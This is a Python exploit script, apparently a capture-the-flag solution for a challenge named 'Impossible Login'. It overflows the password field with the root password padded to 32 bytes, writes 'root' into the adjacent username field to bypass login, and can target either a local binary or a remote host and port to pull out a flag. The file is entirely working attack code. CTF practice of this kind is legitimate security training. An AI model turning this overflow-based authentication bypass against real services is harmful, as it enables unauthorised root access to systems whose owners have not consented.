#!/usr/bin/env python3
import argparse
import re
import socket
import ssl
import subprocess
import sys
import time
from pathlib import Path


CHALLENGE_DIR = Path(__file__).resolve().parent
DEFAULT_BINARY = CHALLENGE_DIR / "logmein"
FLAG_RE = re.compile(rb"(?:MetaCTF|MPTC|flag|picoCTF)\{[^}\r\n]+\}")

USERNAME = b"guest"
ROOT_PASSWORD = b"cant_guess_this"
PASSWORD_TO_USERNAME_OFFSET = 32
PAYLOAD_PASSWORD = ROOT_PASSWORD.ljust(PASSWORD_TO_USERNAME_OFFSET, b"X") + b"root"


def recv_some(sock, timeout=3.0):
    sock.settimeout(0.2)
    end = time.time() + timeout
    data = bytearray()
    while time.time() < end:
        try:
            chunk = sock.recv(4096)
        except (TimeoutError, socket.timeout):
            continue
        if not chunk:
            break
        data.extend(chunk)
    return bytes(data)


def run_remote(host, port, use_ssl=False):
    raw_sock = socket.create_connection((host, port), timeout=8.0)
    if use_ssl:
        context = ssl.create_default_context()
        sock = context.wrap_socket(raw_sock, server_hostname=host)
    else:
        sock = raw_sock

    with sock:
        output = recv_some(sock, 1.0)
        sock.sendall(USERNAME + b"\n")
        output += recv_some(sock, 1.0)
        sock.sendall(PAYLOAD_PASSWORD + b"\n")
        output += recv_some(sock, 3.0)
    return output


def run_local(binary):
    proc = subprocess.Popen(
        [str(binary)],
        cwd=str(binary.resolve().parent),
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
    )
    output, _ = proc.communicate(USERNAME + b"\n" + PAYLOAD_PASSWORD + b"\n", timeout=5.0)
    return output


def main():
    parser = argparse.ArgumentParser(description="Exploit Impossible Login root bypass.")
    parser.add_argument("--host", help="Remote host")
    parser.add_argument("--port", type=int, help="Remote port")
    parser.add_argument("--ssl", action="store_true", help="Use TLS with SNI for remote service")
    parser.add_argument("--binary", type=Path, default=DEFAULT_BINARY, help="Local challenge binary")
    args = parser.parse_args()

    if bool(args.host) != bool(args.port):
        parser.error("--host and --port must be supplied together")

    output = run_remote(args.host, args.port, args.ssl) if args.host else run_local(args.binary)
    sys.stdout.buffer.write(output)

    match = FLAG_RE.search(output)
    if not match:
        print("[-] No flag pattern found", file=sys.stderr)
        return 1

    print(f"[+] FLAG: {match.group(0).decode()}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
